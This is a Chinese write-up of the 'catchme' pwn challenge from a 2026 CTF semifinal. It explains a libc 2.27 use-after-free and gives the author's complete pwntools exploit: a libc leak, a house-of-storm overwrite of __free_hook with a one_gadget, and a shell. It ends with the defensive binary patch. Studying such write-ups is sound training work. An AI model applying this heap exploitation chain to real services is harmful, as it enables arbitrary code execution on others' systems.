---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: catchme
方向: Pwn（UAF · libc 2.27 · house of storm · __free_hook）
来源:
  - 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》2026-04-02
  - https://xz.aliyun.com/news/91900
  - https://github.com/CTF-Archives/2025-CCB-CISCN-Semis
抓取时间: 2026-12-13
完整度: 完整（含作者完整 exp 与补丁字节）
---

# catchme

- 方向：Pwn（AWDP 攻击题）
- 附件：`catchme.zip`（`catchme` 二进制 + `libc.so.6`）
- 作者附的本题及本场全部 Pwn 附件网盘：<https://pan.quark.cn/s/ed26974c74d5>

## 题面

> catchme if you can

## 漏洞分析

**UAF**：`free` 之后指针不清空，`show` 仍能读到已释放的 chunk，可泄露 libc。libc 版本 **2.27**。

**写原语受限**：`edit`（对应菜单 4 的 `set tag`）只能从 chunk **+8 字节偏移**开始写，因此：

- 无法覆盖 chunk 头（`size` 字段）、也无法直接改 `fd`（偏移 0）；
- 常规 tcache poisoning / fastbin dup 全部走不通（都要改 `fd`）；
- **但可以改 `bk`（偏移 8）** —— 正好是 **house of storm** 需要的字段。

作者的判断：**只要堆地址是 `0x56` 开头就可以成功**。程序在 `borrow` 时会吐一个 `token`，其值就是堆地址高字节，等于 `0x56` 才继续，否则重开进程。

## 程序交互

```
>>\n                 # 主菜单提示
1                    # borrow（随后提示 (3)otter\n 要 index）
2                    # delete（随后提示 index:\n）
3                    # show（随后提示 index:\n）
4                    # set_name（index:\n 然后 set tag:\n）
6                    # clean
tag:                 # show 的输出前缀
token(2):            # borrow 时输出的堆地址高字节（十六进制）
```

## 完整 exp（作者原文）

```python
#!/usr/bin/python3
from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s  = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

file_name = './catchme'
p    = process(file_name)
# p  = remote("10.11.253.75", 21733)
elf  = ELF(file_name)
libc = elf.libc


def borrow(idx):
    rt(">>\n")
    sl('1')
    rt("(3)otter\n")
    sl(str(idx))


def delete(idx):
    rt(">>\n")
    sl("2")
    rt("index:\n")
    sl(str(idx))


def show(idx):
    rt(">>\n")
    sl("3")
    rt("index:\n")
    sl(str(idx))


def set_name(idx, content):
    rt(">>\n")
    sl("4")
    rt("index:\n")
    sl(str(idx))
    rt("set tag:\n")
    s(content)


def clean(idx):
    rt(">>\n")
    sl("6")
    rt("index:\n")
    sl(str(idx))


while True:
    # p = remote("10.11.253.75", 21733)
    p = process(file_name)

    # ---- 堆风水：反复 borrow/delete/clean，把 tcache 填满、把堆布局整理成 house of storm 需要的形态 ----
    for i in range(7):
        borrow(3)
        delete(0)
        clean(0)

    borrow(1)   # 0
    borrow(1)   # 1
    delete(0)
    show(0)

    rt("tag:")
    leak_address = u64(p.recv(6).ljust(8, b'\x00'))
    log.info(hex(leak_address))

    libc_base = leak_address - 0x3ebca0          # main_arena+96
    log.info(hex(libc_base))

    borrow(2)   # 2

    # ---- 检查堆地址是否 0x56 开头（house of storm 的硬性前提）----
    rt("token(2):")
    flag_hex_str = p.recvline().strip()
    flag_value   = int(flag_hex_str, 16)
    print(flag_hex_str)

    if flag_value != 0x56:
        p.close()
        continue                                  # 不是 0x56 就重开

    borrow(2)   # 3
    delete(2)

    free_hook_address = libc_base + 0x3ed8e8      # __free_hook
    log.info(hex(free_hook_address))

    payload = p64(free_hook_address - 0x10 - 0x8)
    set_name(2, payload)

    payload  = p64(free_hook_address - 0x10 - 0x8 + 0x8)
    payload += p64(0)
    payload += p64(free_hook_address - 0x18 - 0x10 - 0x8 - 5)
    set_name(0, payload)

    one_gadget = libc_base + 0x4f302
    borrow(3)
    set_name(4, p64(one_gadget))
    delete(0)                                     # free 触发 __free_hook

    it()
```

关键偏移（libc 2.27，本题 `libc.so.6`）：

| 符号 | 偏移 |
|---|---|
| `main_arena+96` | `0x3ebca0` |
| `__free_hook` | `0x3ed8e8` |
| one_gadget | `0x4f302` |

## 防御（AWDP 防守分）

作者给的补丁是一处**等长指令替换**，`free` 后把指针清空：

```
原： 0E25 028  B8 00 00 00 00        mov    eax, 0
改： 0E25 028  48 89 1F              mov    [rdi], rbx
```

（`0E25` 是节偏移前缀、`028` 是相对起址，实际 patch 位置以此为准；长度一致，`B8 00 00 00 00` 五字节换成 `48 89 1F` 三字节 + 两字节 `nop`。）

等价源码意图：

```c
free(chunks[idx]);
chunks[idx] = NULL;      // ← 补的就是这一句
```

## 要点

- 2.27 是最"好打"的堆版本：tcache 无 key、unsorted bin 链完整、`__free_hook` 还在。
- 「只能从 +8 开始写」看似限制，实际把攻击面精确导向 `bk` —— house of storm 正好只需要 `bk`。
- `0x56` 那条判断不是玄学：large bin attack 里伪造的 `size` 必须落在合法区间且对齐，堆地址高字节决定了能否命中，所以只能靠重开进程刷出合适的堆基址。

## 参考

- 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》<https://xz.aliyun.com/news/91900>
- 附件网盘 <https://pan.quark.cn/s/ed26974c74d5>
- 原仓库 <https://github.com/CTF-Archives/2025-CCB-CISCN-Semis>
